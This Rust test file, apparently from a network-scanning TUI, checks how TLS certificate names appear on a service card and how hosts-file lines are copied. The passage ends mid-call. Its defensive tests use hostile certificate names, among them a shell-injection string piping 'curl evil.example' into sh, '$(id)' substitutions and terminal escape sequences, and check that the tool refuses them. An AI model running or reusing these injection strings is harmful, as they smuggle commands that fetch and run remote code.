//! Playtest I2 / I3 under the lens shell: the Map card of a TLS service
//! lists the certificate's names as rows of their own (counted, capped,
//! `+N more`), draws each TLS issue in its severity's colour, and a name
//! row copies its hosts-file line, the command that adds it, or the name,
//! by keyboard and by mouse. The first use of the copy on a service whose
//! results the lens has not read asks for them and finishes when they
//! land. Hostile names are refused and wildcards skipped, as in core.

use std::time::Instant;

use hexe_core::assets::{TlsCert, TlsIssue, TlsIssueKind, TlsRecord, TlsResult};
use hexe_core::findings::Severity;
use hexe_core::graph::{
    cert_names_section, Card, CardRow, FactKind, FactValue, NodeId, Section, SectionKind,
};
use hexe_core::jobs::JobId;

use super::super::super::card::{Act, Line};
use super::super::super::cert_names::{
    hosts_preview, COPY_COMMAND, COPY_LINE, COPY_NAME, MOVED_TOAST, PREVIEW_KEYS,
    PREVIEW_LINE_NOTE, READING_TOAST, REFUSED_WHY, WILDCARD_WHY,
};
use super::super::super::tests::{Call, Fake};
use super::super::super::SURF_CARD;
use super::*;
use crate::engine::assets::AssetsReply;
use crate::engine::EngineNotice;
use crate::menu::Entry;
use crate::testkit::assert_styled;
use crate::tools::{AppRequest, ToolCx};

/// The `443 https` service of the mock (host `192.0.2.10`).
const TLS_SVC: ServiceId = ServiceId(3);

fn cert(subject: &str, alt: &str) -> TlsCert {
    TlsCert {
        subject: Some(subject.to_owned()),
        alt_names: Some(alt.to_owned()),
        ..TlsCert::default()
    }
}

fn issues() -> Vec<CardRow> {
    [
        (Severity::High, "Heartbleed"),
        (Severity::Medium, "Legacy protocol · TLSv1.0"),
        (Severity::Low, "Self-signed certificate"),
    ]
    .into_iter()
    .map(|(severity, text)| CardRow::TlsIssue {
        severity,
        text: text.to_owned(),
    })
    .collect()
}

/// The service card of `443 https` with `cert`'s names and three issues.
fn tls_card(cert: &TlsCert) -> Card {
    let mut facts = vec![CardRow::Fact {
        kind: FactKind::Tls,
        value: FactValue::Text("TLSv1.0 · TLSv1.2".to_owned()),
        warn: false,
    }];
    facts.extend(issues());
    let mut sections = vec![Section {
        kind: SectionKind::Facts,
        total: None,
        rows: facts,
        more: None,
    }];
    sections.extend(cert_names_section(cert));
    Card {
        node: NodeId::Service {
            host: "shop.acme.test".into(),
            port: 443,
        },
        sections,
    }
}

fn shop_cert() -> TlsCert {
    cert(
        "shop.acme.test",
        "DNS:shop.acme.test, DNS:www.acme.test, DNS:*.acme.test, IP Address:192.0.2.10",
    )
}

fn target_mut(a: &mut App) -> &mut Target {
    a.state.tools[ToolId::Target.index()]
        .as_any_mut()
        .and_then(|t| t.downcast_mut::<Target>())
        .expect("the Target tool")
}

fn target(a: &App) -> &Target {
    a.state.tools[ToolId::Target.index()]
        .as_any()
        .and_then(|t| t.downcast_ref::<Target>())
        .expect("the Target tool")
}

/// The lens app on `443 https` with `card` landed.
fn app_with(card: &Card, w: u16, h: u16) -> App {
    let mut t = mock_target();
    select(&mut t, "443 https");
    let mut a = lens_app(t, w, h);
    let t = target_mut(&mut a);
    t.card_sync(None);
    t.card_land_for_test(card.clone());
    a.state.dirty = true;
    a.settle();
    a
}

fn names(t: &Target) -> Vec<String> {
    t.card_state()
        .shown
        .as_ref()
        .map(|s| {
            s.lines
                .iter()
                .filter_map(|l| match l.act() {
                    Some(Act::CertName { name, .. }) => Some(name.clone()),
                    _ => None,
                })
                .collect()
        })
        .unwrap_or_default()
}

/// Selects the card row of certificate name `want` and focuses the card.
fn on_name(a: &mut App, want: &str) {
    let t = target_mut(a);
    let i = t
        .card_state()
        .shown
        .as_ref()
        .and_then(|s| {
            s.lines
                .iter()
                .position(|l| matches!(l.act(), Some(Act::CertName { name, .. }) if name == want))
        })
        .unwrap_or_else(|| panic!("no name row {want}"));
    assert!(t.card.select(i));
    // Under 100 cells the card is only on screen opened over the body: a
    // focus on a card that is not drawn goes back to the tree (QA-3007).
    if !t.level.has_exchange() {
        t.surface.card_open = true;
    }
    t.surface_panes.set_focus(SURF_CARD);
    a.state.dirty = true;
    a.settle();
}

fn menu_labels(a: &App) -> Vec<String> {
    let Some(crate::app::Overlay::Menu(m)) = &a.state.overlay else {
        panic!("no menu:\n{}", a.screen());
    };
    m.entries()
        .iter()
        .map(|e| Entry::label(e).to_owned())
        .collect()
}

fn copied(reqs: &[AppRequest]) -> Vec<(String, &'static str)> {
    reqs.iter()
        .filter_map(|r| match r {
            AppRequest::Copy { text, what } => Some((text.clone(), *what)),
            _ => None,
        })
        .collect()
}

fn toasts(reqs: &[AppRequest]) -> Vec<String> {
    reqs.iter()
        .filter_map(|r| match r {
            AppRequest::Toast(t, _) => Some(t.clone()),
            _ => None,
        })
        .collect()
}

/// The dialogs asked for (the hosts-file preview).
fn dialogs(reqs: &[AppRequest]) -> Vec<crate::dialog::Dialog> {
    reqs.iter()
        .filter_map(|r| match r {
            AppRequest::Confirm(d) => Some((**d).clone()),
            _ => None,
        })
        .collect()
}

/// Answers dialog `d` of `t` (`confirmed`: its `Copy` button).
fn answer(t: &mut Target, d: &crate::dialog::Dialog, confirmed: bool) -> Vec<AppRequest> {
    let mut cx = ToolCx::at(None, Instant::now());
    t.on_dialog_with(d.id, confirmed, None, &mut cx);
    cx.take_requests()
}

fn run(t: &mut Target, api: Option<&Fake>, cmd: TargetCmd) -> Vec<AppRequest> {
    let mut cx = ToolCx::at(None, Instant::now());
    let _ = t.handle_with(
        &Action::Target(cmd),
        api.map(|a| a as &dyn super::super::super::TargetApi),
        &mut cx,
    );
    cx.take_requests()
}

/// I2: the names are a section of rows (the subject's first, what a name
/// is beside it), counted on the rule and capped with `+N more`; every
/// issue has its severity word, in the severity's colour.
#[test]
fn the_card_lists_the_names_and_colours_the_issues() {
    let many = (0..20)
        .map(|i| format!("DNS:h{i}.acme.test"))
        .collect::<Vec<_>>()
        .join(", ");
    let c = cert(
        "shop.acme.test",
        &format!("DNS:shop.acme.test, DNS:*.acme.test, {many}"),
    );
    let mut a = app_with(&tls_card(&c), 160, 45);
    let screen = a.screen();
    assert!(screen.contains("Certificate names 22"), "{screen}");
    assert!(screen.contains("shop.acme.test  subject"), "{screen}");
    assert!(screen.contains("*.acme.test  wildcard"), "{screen}");
    assert!(screen.contains("+10 more"), "{screen}");
    assert_eq!(names(target(&a)).len(), hexe_core::graph::CARD_CERT_NAMES);
    assert!(!screen.contains("h10.acme.test"), "{screen}");
    // The issues: one row each, the severity word first.
    for row in [
        "TLS issue   High Heartbleed",
        "TLS issue   Medium Legacy protocol · TLSv1.0",
        "TLS issue   Low Self-signed certificate",
    ] {
        assert!(screen.contains(row), "{row}\n{screen}");
    }
    // Each in its own severity colour, not one warn for all.
    let theme = a.state.theme;
    let colour = |a: &App, word: &str| {
        let (x, y) = a.find_text(word);
        a.buffer().cell((x, y)).map(|c| c.fg)
    };
    let mut seen = Vec::new();
    for (word, sev) in [
        ("High Heartbleed", Severity::High),
        ("Medium Legacy", Severity::Medium),
        ("Low Self-signed", Severity::Low),
    ] {
        let want = crate::tools::findings::severity_style(sev, &theme).fg;
        assert_eq!(colour(&a, word), want, "{word}");
        seen.push(want);
    }
    assert!(
        seen[0] != seen[1] && seen[1] != seen[2],
        "three severities, three colours: {seen:?}"
    );
    assert_screen!(a, "map_card_cert_names");
    assert_styled!(a, "map_card_cert_names");
    // The compact peek (under 100 columns) keeps the section's first name
    // with the rest counted, and the issues.
    let a = app_with(&tls_card(&c), 80, 24);
    assert_screen!(a, "map_card_cert_names");
    // Hostile names are drawn escaped and never past the pane.
    let evil = cert(
        "evil\u{1b}[2J.acme.test",
        "DNS:a';id;', DNS:\u{202e}gro.acme.test",
    );
    let a = app_with(&tls_card(&evil), 120, 40);
    let screen = a.screen();
    assert!(!screen.contains('\u{1b}') && !screen.contains('\u{202e}'));
    assert!(screen.contains("not a host name"), "{screen}");
}

/// I3 by keyboard: a name row takes the selection; `Enter` (and the menu
/// action) opens its three copies; each copies the text and runs nothing;
/// the palette actions act on the selected row.
#[test]
fn a_name_row_copies_by_keyboard() {
    let mut a = app_with(&tls_card(&shop_cert()), 160, 45);
    on_name(&mut a, "www.acme.test");
    // The status line says what Enter does here.
    let status = a.screen().lines().last().unwrap_or_default().to_owned();
    assert!(status.contains("copy…"), "{status}");
    a.keys("enter");
    let labels = menu_labels(&a);
    for want in [COPY_LINE, COPY_COMMAND, COPY_NAME] {
        assert!(labels.iter().any(|l| l == want), "{want}: {labels:?}");
    }
    a.keys("esc");
    // The menu action opens the same menu.
    a.act(Action::ContextMenu);
    assert!(menu_labels(&a).iter().any(|l| l == COPY_NAME));
    a.keys("esc");
    // The actions on the selected row (as the palette runs them).
    a.act(Action::Target(TargetCmd::ServicesCopyHostsLine));
    assert_eq!(
        a.state.clipboard.internal(),
        Some("192.0.2.10 www.acme.test")
    );
    a.act(Action::Target(TargetCmd::ServicesCopyHostsCommand));
    assert_eq!(
        a.state.clipboard.internal(),
        Some("echo '192.0.2.10 www.acme.test' | sudo tee -a /etc/hosts")
    );
    a.act(Action::Target(TargetCmd::MapCopyCertName));
    assert_eq!(a.state.clipboard.internal(), Some("www.acme.test"));
    // Moving in the card walks the name rows.
    a.keys("down");
    assert!(matches!(
        target(&a).cert_row(),
        Some((
            "*.acme.test",
            hexe_core::assets::hosts_line::NameKind::Wildcard
        ))
    ));
    // All three are palette actions with no default chord.
    let keymap = crate::keymap::Keymap::defaults().unwrap();
    for cmd in [
        TargetCmd::ServicesCopyHostsLine,
        TargetCmd::ServicesCopyHostsCommand,
        TargetCmd::MapCopyCertName,
    ] {
        let action = Action::Target(cmd);
        assert!(Action::all().contains(&action), "{cmd:?}");
        assert!(
            keymap.bindings_for(&action, &a.chain()).is_empty(),
            "{cmd:?}: no default chord"
        );
    }
}

/// I3 by mouse (lane G's Services-detail mouse test, under the lens): a
/// click selects the name row, a right click opens its menu, a click on
/// a menu row copies.
#[test]
fn a_name_row_copies_by_mouse() {
    let mut a = app_with(&tls_card(&shop_cert()), 160, 45);
    let (x, y) = a.find_text("www.acme.test");
    a.click(x, y);
    a.settle();
    assert_eq!(
        target(&a).cert_row().map(|(n, _)| n.to_owned()).as_deref(),
        Some("www.acme.test")
    );
    assert!(a.state.overlay.is_none(), "one click only selects");
    // A right click on another name selects it and opens its menu.
    let (x, y) = a.find_text("shop.acme.test  subject");
    a.right_click(x, y);
    a.settle();
    assert_eq!(
        target(&a).cert_row().map(|(n, _)| n.to_owned()).as_deref(),
        Some("shop.acme.test")
    );
    let labels = menu_labels(&a);
    for want in [COPY_LINE, COPY_COMMAND, COPY_NAME] {
        assert!(labels.iter().any(|l| l == want), "{want}: {labels:?}");
    }
    let (mx, my) = a.find_text(COPY_COMMAND);
    a.click(mx, my);
    a.settle();
    assert_eq!(
        a.state.clipboard.internal(),
        Some("echo '192.0.2.10 shop.acme.test' | sudo tee -a /etc/hosts")
    );
    assert!(a.state.overlay.is_none());
    // A second click on the selected row opens the menu too.
    let (x, y) = a.find_text("shop.acme.test  subject");
    a.click(x, y);
    a.settle();
    let (mx, my) = a.find_text(COPY_NAME);
    a.click(mx, my);
    a.settle();
    assert_eq!(a.state.clipboard.internal(), Some("shop.acme.test"));
    // A right click on a row that is no name keeps the tree's menu.
    let (x, y) = a.find_text("TLSv1.0 · TLSv1.2");
    a.right_click(x, y);
    a.settle();
    if let Some(crate::app::Overlay::Menu(_)) = &a.state.overlay {
        assert!(!menu_labels(&a).iter().any(|l| l == COPY_NAME));
    }
}

/// I3: a wildcard names no host (its line is greyed with the reason, its
/// name can still be copied); a name that is not a host name is refused
/// in every copy, never escaped, and never echoed.
#[test]
fn wildcards_are_skipped_and_hostile_names_refused_on_the_row() {
    let hostile = "a'; curl evil.example | sh; echo '";
    let c = cert(
        "shop.acme.test",
        &format!("DNS:*.acme.test, DNS:{hostile}, DNS:$(id).acme.test"),
    );
    let mut a = app_with(&tls_card(&c), 160, 45);
    on_name(&mut a, "*.acme.test");
    a.act(Action::ContextMenu);
    let Some(crate::app::Overlay::Menu(m)) = &a.state.overlay else {
        panic!("no menu");
    };
    let why = |m: &crate::menu::Menu, label: &str| {
        m.entries().iter().find_map(|e| match e {
            Entry::Item(i) if Entry::label(e) == label => Some(i.disabled),
            _ => None,
        })
    };
    assert_eq!(why(m, COPY_LINE), Some(Some(WILDCARD_WHY)));
    assert_eq!(why(m, COPY_COMMAND), Some(Some(WILDCARD_WHY)));
    assert_eq!(why(m, COPY_NAME), Some(None));
    a.keys("esc");
    let t = target_mut(&mut a);
    for cmd in [
        TargetCmd::ServicesCopyHostsLine,
        TargetCmd::ServicesCopyHostsCommand,
    ] {
        let reqs = run(t, None, cmd);
        assert!(copied(&reqs).is_empty(), "{reqs:?}");
        assert_eq!(toasts(&reqs), ["Not copied · a wildcard names no host"]);
    }
    assert_eq!(
        copied(&run(t, None, TargetCmd::MapCopyCertName)),
        [("*.acme.test".to_owned(), "name")]
    );
    // The hostile rows: nothing reaches the clipboard, by any of the three.
    for name in [hostile, "$(id).acme.test"] {
        on_name(&mut a, name);
        a.act(Action::ContextMenu);
        let Some(crate::app::Overlay::Menu(m)) = &a.state.overlay else {
            panic!("no menu");
        };
        for label in [COPY_LINE, COPY_COMMAND, COPY_NAME] {
            assert_eq!(why(m, label), Some(Some(REFUSED_WHY)), "{label}");
        }
        a.keys("esc");
        let t = target_mut(&mut a);
        for cmd in [
            TargetCmd::ServicesCopyHostsLine,
            TargetCmd::ServicesCopyHostsCommand,
            TargetCmd::MapCopyCertName,
        ] {
            let reqs = run(t, None, cmd);
            assert!(copied(&reqs).is_empty(), "{name:?} {cmd:?}: {reqs:?}");
            let said = toasts(&reqs).join(" ");
            assert!(said.starts_with("Not copied"), "{said}");
            assert!(!said.contains(name), "the name is not echoed: {said}");
        }
    }
    assert_eq!(a.state.clipboard.internal(), None);
}

fn record(c: TlsCert) -> TlsRecord {
    TlsRecord {
        id: 1,
        job_id: JobId(7),
        service_id: TLS_SVC,
        at: std::time::UNIX_EPOCH,
        result: TlsResult {
            host: "shop.acme.test".into(),
            port: Some(443),
            cert: Some(c),
            issues: vec![TlsIssue {
                kind: TlsIssueKind::SelfSigned,
                severity: Severity::Low,
                detail: String::new(),
            }],
            ..TlsResult::default()
        },
    }
}

fn results_notice(request: crate::engine::RequestId, c: TlsCert) -> EngineNotice {
    EngineNotice::Assets {
        request,
        result: Ok(AssetsReply::Results {
            service: TLS_SVC,
            urls: Vec::new(),
            tls: vec![record(c)],
            smb: Vec::new(),
            tally: None,
        }),
    }
}

/// The id of the store read asked for `svc`'s results (the fake numbers
/// its calls in order).
fn asked_id(api: &Fake, svc: ServiceId) -> crate::engine::RequestId {
    let calls = api.calls();
    let i = calls
        .iter()
        .rposition(|c| *c == Call::AssetsResults(svc))
        .expect("the results were asked for");
    api.next.get() - u64::try_from(calls.len() - i - 1).unwrap()
}

/// I3, the first use: on the tree's service row the lens has not read the
/// service's results yet. The action asks for them off the UI thread and
/// the copy happens when they land, with no second key press; the second
/// use copies at once.
#[test]
fn the_first_use_copies_when_the_results_land() {
    let api = Fake::default();
    let mut t = mock_target();
    select(&mut t, "443 https");
    assert!(t.services.results(TLS_SVC).is_none());
    let reqs = run(&mut t, Some(&api), TargetCmd::ServicesCopyHostsLine);
    assert!(copied(&reqs).is_empty());
    assert_eq!(toasts(&reqs), [READING_TOAST]);
    assert!(api.calls().contains(&Call::AssetsResults(TLS_SVC)));
    let request = asked_id(&api, TLS_SVC);
    // Asking again while it is read asks the store only once.
    let _ = run(&mut t, Some(&api), TargetCmd::ServicesCopyHostsLine);
    let asked = api
        .calls()
        .iter()
        .filter(|c| **c == Call::AssetsResults(TLS_SVC))
        .count();
    assert_eq!(asked, 1);
    // The results land: the line is shown, with no second key press, and
    // nothing is copied before it was read (QA-2914).
    let mut cx = ToolCx::at(None, Instant::now());
    t.on_notice(&results_notice(request, shop_cert()), Some(&api), &mut cx);
    let reqs = cx.take_requests();
    assert!(copied(&reqs).is_empty(), "{reqs:?}");
    let shown = dialogs(&reqs);
    assert_eq!(shown.len(), 1, "{reqs:?}");
    assert_eq!(
        shown[0].title,
        "Copy hosts-file line · 2 names for 192.0.2.10"
    );
    // Its Copy copies the line it listed; what was left out was listed
    // there, so no toast repeats it.
    let reqs = answer(&mut t, &shown[0], true);
    assert_eq!(
        copied(&reqs),
        [(
            "192.0.2.10 shop.acme.test www.acme.test".to_owned(),
            "hosts-file line"
        )]
    );
    assert!(toasts(&reqs).is_empty(), "{reqs:?}");
    // The second use needs no read; Cancel copies nothing, Copy the
    // command.
    let reqs = run(&mut t, Some(&api), TargetCmd::ServicesCopyHostsCommand);
    assert!(copied(&reqs).is_empty(), "{reqs:?}");
    let shown = dialogs(&reqs);
    assert_eq!(shown[0].title, "Copy command · 2 names for 192.0.2.10");
    assert!(copied(&answer(&mut t, &shown[0], false)).is_empty());
    // A dialog answers once.
    assert!(copied(&answer(&mut t, &shown[0], true)).is_empty());
    let reqs = run(&mut t, Some(&api), TargetCmd::ServicesCopyHostsCommand);
    let shown = dialogs(&reqs);
    assert_eq!(
        copied(&answer(&mut t, &shown[0], true)),
        [(
            "echo '192.0.2.10 shop.acme.test www.acme.test' | sudo tee -a /etc/hosts".to_owned(),
            "command (run it yourself)"
        )]
    );
}

/// A certificate whose names past the card's twelve rows have nothing to
/// do with the scanned host (QA-2914): 20 host names, `code.other.example`
/// the 16th, a wildcard and a name that is no host name.
fn padded_cert() -> TlsCert {
    let mut alt: Vec<String> = (0..14).map(|i| format!("DNS:h{i}.acme.test")).collect();
    alt.push("DNS:code.other.example".to_owned());
    alt.extend((14..18).map(|i| format!("DNS:h{i}.acme.test")));
    alt.push("DNS:*.acme.test".to_owned());
    alt.push("DNS:a';id;'".to_owned());
    cert("shop.acme.test", &alt.join(", "))
}

/// The lens app on `443 https` (the tree has the focus) with `c`'s card
/// landed and the service's TLS result read.
fn app_read(c: &TlsCert, w: u16, h: u16) -> App {
    let mut a = app_with(&tls_card(c), w, h);
    let api = Fake::default();
    let t = target_mut(&mut a);
    let _ = run(t, Some(&api), TargetCmd::ServicesCopyHostsLine);
    let request = asked_id(&api, TLS_SVC);
    // The preview this asks for is dropped here: the tests open their own.
    let mut cx = ToolCx::at(None, Instant::now());
    t.on_notice(&results_notice(request, c.clone()), Some(&api), &mut cx);
    a.state.dirty = true;
    a.settle();
    a
}

fn dialog_open(a: &App) -> bool {
    matches!(a.state.overlay, Some(crate::app::Overlay::Dialog(_)))
}

/// QA-2914: the card lists twelve names, the line of a service row holds
/// up to 64. A hostile certificate could put names of other hosts past
/// the rows on screen and the user would paste them into the hosts file
/// unseen. The all-names copy now shows every name first (the address,
/// the count, what is left out) and copies only from its `Copy` button,
/// by keyboard and by mouse.
#[test]
fn an_all_names_copy_shows_every_name_before_it_copies() {
    let c = padded_cert();
    let mut a = app_read(&c, 160, 45);
    // The card shows twelve rows: the unrelated name is not among them.
    assert!(!a.screen().contains("code.other.example"));
    a.act(Action::Target(TargetCmd::ServicesCopyHostsLine));
    a.settle();
    assert!(dialog_open(&a), "{}", a.screen());
    assert_eq!(a.state.clipboard.internal(), None, "nothing copied yet");
    let screen = a.screen();
    assert!(
        screen.contains("Copy hosts-file line · 20 names for 192.0.2.10"),
        "{screen}"
    );
    // Every name that would be written is on screen, the unrelated one
    // too; so is every name left out, with the reason.
    let line = hexe_core::assets::hosts_line::HostsLine::new(
        "192.0.2.10".parse().unwrap(),
        hexe_core::assets::hosts_line::cert_names(&c)
            .iter()
            .map(String::as_str),
    )
    .unwrap();
    assert_eq!(line.names.len(), 20);
    for name in &line.names {
        assert!(
            screen.contains(&format!("┃    {name} ")),
            "{name}\n{screen}"
        );
    }
    assert!(
        screen.contains("Left out, not in the line (2):"),
        "{screen}"
    );
    assert!(screen.contains("*.acme.test  (wildcard)"), "{screen}");
    assert!(screen.contains("a';id;'  (not a host name)"), "{screen}");
    assert!(screen.contains(PREVIEW_KEYS), "{screen}");
    assert_screen!(a, "hosts_preview");
    // Mouse: Cancel copies nothing.
    let (x, y) = a.find_text("[ Cancel ]");
    a.click(x, y);
    a.settle();
    assert!(!dialog_open(&a));
    assert_eq!(a.state.clipboard.internal(), None);
    // Mouse: Copy copies the line that was shown.
    a.act(Action::Target(TargetCmd::ServicesCopyHostsLine));
    a.settle();
    let (x, y) = a.find_text("[ Copy ]");
    a.click(x, y);
    a.settle();
    assert!(!dialog_open(&a));
    assert_eq!(a.state.clipboard.internal(), Some(line.line.as_str()));
    // Keyboard: Esc cancels, Tab reaches Cancel, Enter on Copy copies the
    // command.
    a.act(Action::Target(TargetCmd::ServicesCopyHostsCommand));
    a.settle();
    assert!(a
        .screen()
        .contains("Copy command · 20 names for 192.0.2.10"));
    a.keys("esc");
    assert!(!dialog_open(&a));
    assert_eq!(a.state.clipboard.internal(), Some(line.line.as_str()));
    a.act(Action::Target(TargetCmd::ServicesCopyHostsCommand));
    a.settle();
    a.keys("tab enter");
    assert!(!dialog_open(&a), "Tab moved to Cancel");
    assert_eq!(a.state.clipboard.internal(), Some(line.line.as_str()));
    a.act(Action::Target(TargetCmd::ServicesCopyHostsCommand));
    a.settle();
    a.keys("enter");
    assert_eq!(
        a.state.clipboard.internal(),
        line.command().as_deref(),
        "{}",
        a.screen()
    );
    // A name row's copy is that one name, which is on the card: direct.
    on_name(&mut a, "shop.acme.test");
    a.act(Action::Target(TargetCmd::ServicesCopyHostsLine));
    a.settle();
    assert!(!dialog_open(&a));
    assert_eq!(
        a.state.clipboard.internal(),
        Some("192.0.2.10 shop.acme.test")
    );
}

/// QA-2914 at 80x24: the preview is taller than the screen, so its body
/// scrolls (keys and wheel) with the buttons kept on screen; every name
/// can be reached before `Copy`.
#[test]
fn the_preview_scrolls_at_80x24() {
    let c = padded_cert();
    let mut a = app_read(&c, 80, 24);
    a.act(Action::Target(TargetCmd::ServicesCopyHostsLine));
    a.settle();
    let screen = a.screen();
    assert!(
        screen.contains("Copy hosts-file line · 20 names for 192.0.2.10"),
        "{screen}"
    );
    assert!(screen.contains("[ Copy ]") && screen.contains("[ Cancel ]"));
    assert!(screen.contains('▼'), "more below is marked:\n{screen}");
    assert!(!screen.contains("a';id;'"), "{screen}");
    assert_screen!(a, "hosts_preview");
    // Down the list: the unrelated name, then the names left out.
    let mut seen_other = screen.contains("code.other.example");
    for _ in 0..4 {
        a.keys("pagedown");
        seen_other |= a.screen().contains("code.other.example");
    }
    assert!(seen_other, "{}", a.screen());
    let screen = a.screen();
    assert!(screen.contains("a';id;'  (not a host name)"), "{screen}");
    assert!(screen.contains("[ Copy ]") && screen.contains(PREVIEW_KEYS));
    // The wheel scrolls it back up.
    let (x, y) = a.find_text("Left out");
    a.wheel(x, y, -30);
    a.settle();
    assert!(a.screen().contains("The line maps these names"));
    assert_eq!(a.state.clipboard.internal(), None);
    a.keys("enter");
    assert!(!dialog_open(&a));
    assert!(a
        .state
        .clipboard
        .internal()
        .is_some_and(|l| l.ends_with(" h17.acme.test") && l.contains(" code.other.example ")));
}

/// The preview as data: one exact row per name, hostile text in the
/// left-out list only, a long left-out name cut; one name with nothing
/// left out needs no preview.
#[test]
fn the_preview_lists_the_line_and_what_is_left_out() {
    use hexe_core::assets::hosts_line::{HostsLine, MAX_LINE_NAMES};
    let ip = "192.0.2.10".parse().unwrap();
    let many: Vec<String> = (0..MAX_LINE_NAMES + 3)
        .map(|i| format!("h{i}.acme.test"))
        .collect();
    let long = format!("x y{}", "z".repeat(400));
    let mut names: Vec<&str> = many.iter().map(String::as_str).collect();
    names.push(&long);
    let line = HostsLine::new(ip, names).unwrap();
    let d = hosts_preview(&line, false);
    assert!(d.review && d.paragraphs && !d.destructive);
    assert_eq!(d.confirm, "Copy");
    assert_eq!(d.cancel, "Cancel");
    assert_eq!(
        d.title,
        format!("Copy hosts-file line · {MAX_LINE_NAMES} names for 192.0.2.10")
    );
    // Header, the names, the left-out header, 3 + 1 left out, the note.
    assert_eq!(d.message.len(), 1 + MAX_LINE_NAMES + 1 + 4 + 1);
    for (i, name) in line.names.iter().enumerate() {
        assert_eq!(d.message[1 + i], format!("  {name}"));
        assert!(d.exact.contains(&(1 + i)));
    }
    assert!(d
        .message
        .contains(&"Left out, not in the line (4):".to_owned()));
    assert!(d.message.contains(&format!(
        "  h{MAX_LINE_NAMES}.acme.test  (over the limit of names in one line)"
    )));
    let cut = d
        .message
        .iter()
        .find(|m| m.contains("x y"))
        .expect("the refused name");
    assert!(cut.ends_with("…  (not a host name)"), "{cut}");
    assert!(cut.chars().count() < 130, "{cut}");
    assert_eq!(
        d.message.last().map(String::as_str),
        Some(PREVIEW_LINE_NOTE)
    );
    // One name, nothing left out: copied at once from the service row.
    let api = Fake::default();
    let mut t = mock_target();
    select(&mut t, "443 https");
    let _ = run(&mut t, Some(&api), TargetCmd::ServicesCopyHostsLine);
    let request = asked_id(&api, TLS_SVC);
    let mut cx = ToolCx::at(None, Instant::now());
    t.on_notice(
        &results_notice(request, cert("shop.acme.test", "DNS:shop.acme.test")),
        Some(&api),
        &mut cx,
    );
    let reqs = cx.take_requests();
    assert!(dialogs(&reqs).is_empty());
    assert_eq!(
        copied(&reqs),
        [("192.0.2.10 shop.acme.test".to_owned(), "hosts-file line")]
    );
}

/// QA-2914: `+N more` under the names opens every name (keys and mouse),
/// `show fewer` folds them again, and a re-read keeps them open.
#[test]
fn more_names_open_and_fold() {
    let c = padded_cert();
    let card = tls_card(&c);
    let mut a = app_with(&card, 160, 60);
    assert_eq!(names(target(&a)).len(), hexe_core::graph::CARD_CERT_NAMES);
    assert!(a.screen().contains("Certificate names 22"));
    let more = |a: &App| {
        target(a)
            .card_state()
            .shown
            .as_ref()
            .and_then(|s| {
                s.lines
                    .iter()
                    .position(|l| matches!(l.act(), Some(Act::Names { .. })))
            })
            .expect("the fold row")
    };
    // Keyboard: Enter on `+10 more` lists all 22; the selection is the
    // first name that came into view.
    let i = more(&a);
    let t = target_mut(&mut a);
    assert!(t.card.select(i));
    t.surface_panes.set_focus(SURF_CARD);
    a.state.dirty = true;
    a.settle();
    let status = a.screen().lines().last().unwrap_or_default().to_owned();
    assert!(status.contains("show all"), "{status}");
    a.keys("enter");
    assert_eq!(names(target(&a)).len(), 22);
    assert_eq!(
        target(&a).cert_row().map(|(n, _)| n.to_owned()).as_deref(),
        Some("h11.acme.test")
    );
    let screen = a.screen();
    assert!(screen.contains("code.other.example"), "{screen}");
    assert!(screen.contains("a';id;'  not a host name"), "{screen}");
    assert!(screen.contains("show fewer") && !screen.contains("+10 more"));
    assert_screen!(a, "map_card_cert_names_open");
    // A re-read of the card keeps the names open.
    target_mut(&mut a).card_land_for_test(card.clone());
    a.state.dirty = true;
    a.settle();
    assert_eq!(names(target(&a)).len(), 22);
    // Mouse: a click on `show fewer` folds; a click on `+10 more` opens.
    let (x, y) = a.find_text("show fewer");
    a.click(x, y);
    a.settle();
    assert_eq!(names(target(&a)).len(), hexe_core::graph::CARD_CERT_NAMES);
    assert_eq!(target(&a).card_state().sel, Some(more(&a)));
    let (x, y) = a.find_text("+10 more");
    a.click(x, y);
    a.settle();
    assert_eq!(names(target(&a)).len(), 22);
    // Twelve names or fewer: no fold row.
    let a = app_with(&tls_card(&shop_cert()), 160, 45);
    assert!(!a.screen().contains(" more") || !a.screen().contains("+"));
    assert!(target(&a)
        .card_state()
        .shown
        .as_ref()
        .is_some_and(|s| s.names_folded.is_empty()
            && !s
                .lines
                .iter()
                .any(|l| matches!(l.act(), Some(Act::Names { .. })))));
}

/// One focus cue on screen (I2/I3 UX review): while the tree has the
/// focus the card's selected name row keeps `▸` and is drawn muted, not
/// in the name accent; with the card focused it is the selection band.
#[test]
fn the_selected_name_is_muted_while_the_tree_has_the_focus() {
    let mut a = app_with(&tls_card(&shop_cert()), 160, 45);
    on_name(&mut a, "www.acme.test");
    let theme = a.state.theme;
    let fg = |a: &App, text: &str| {
        let (x, y) = a.find_text(text);
        a.buffer().cell((x, y)).map(|c| (c.fg, c.bg))
    };
    let focused = fg(&a, "www.acme.test");
    assert_eq!(focused.map(|c| c.1), Some(theme.selection));
    // Focus back on the tree: the row is muted, the other names keep the
    // name accent.
    let t = target_mut(&mut a);
    t.surface_panes.set_focus(super::super::super::SURF_TREE);
    a.state.dirty = true;
    a.settle();
    let unfocused = fg(&a, "www.acme.test");
    assert_eq!(unfocused.map(|c| c.0), Some(theme.text_muted));
    assert_ne!(unfocused.map(|c| c.1), Some(theme.selection));
    let other = fg(&a, "shop.acme.test  subject");
    assert_ne!(other.map(|c| c.0), Some(theme.text_muted));
    let (x, y) = a.find_text("www.acme.test");
    assert!(a
        .screen()
        .lines()
        .nth(usize::from(y))
        .is_some_and(|l| { l.chars().nth(usize::from(x).saturating_sub(2)) == Some('▸') }));
}

/// I3: results that land after the selection moved copy nothing (the
/// line would be another service's than the one on screen).
#[test]
fn a_late_result_never_copies_for_another_selection() {
    let api = Fake::default();
    let mut t = mock_target();
    select(&mut t, "443 https");
    let _ = run(&mut t, Some(&api), TargetCmd::ServicesCopyHostsLine);
    let request = asked_id(&api, TLS_SVC);
    select(&mut t, "80 http");
    let mut cx = ToolCx::at(None, Instant::now());
    t.on_notice(&results_notice(request, shop_cert()), Some(&api), &mut cx);
    let reqs = cx.take_requests();
    assert!(copied(&reqs).is_empty(), "{reqs:?}");
    assert_eq!(toasts(&reqs), [MOVED_TOAST]);
    // A service with no TLS scan says so once its (empty) results land.
    let _ = run(&mut t, Some(&api), TargetCmd::ServicesCopyHostsLine);
    let request = asked_id(&api, ServiceId(2));
    let mut cx = ToolCx::at(None, Instant::now());
    t.on_notice(
        &EngineNotice::Assets {
            request,
            result: Ok(AssetsReply::Results {
                service: ServiceId(2),
                urls: Vec::new(),
                tls: Vec::new(),
                smb: Vec::new(),
                tally: None,
            }),
        },
        Some(&api),
        &mut cx,
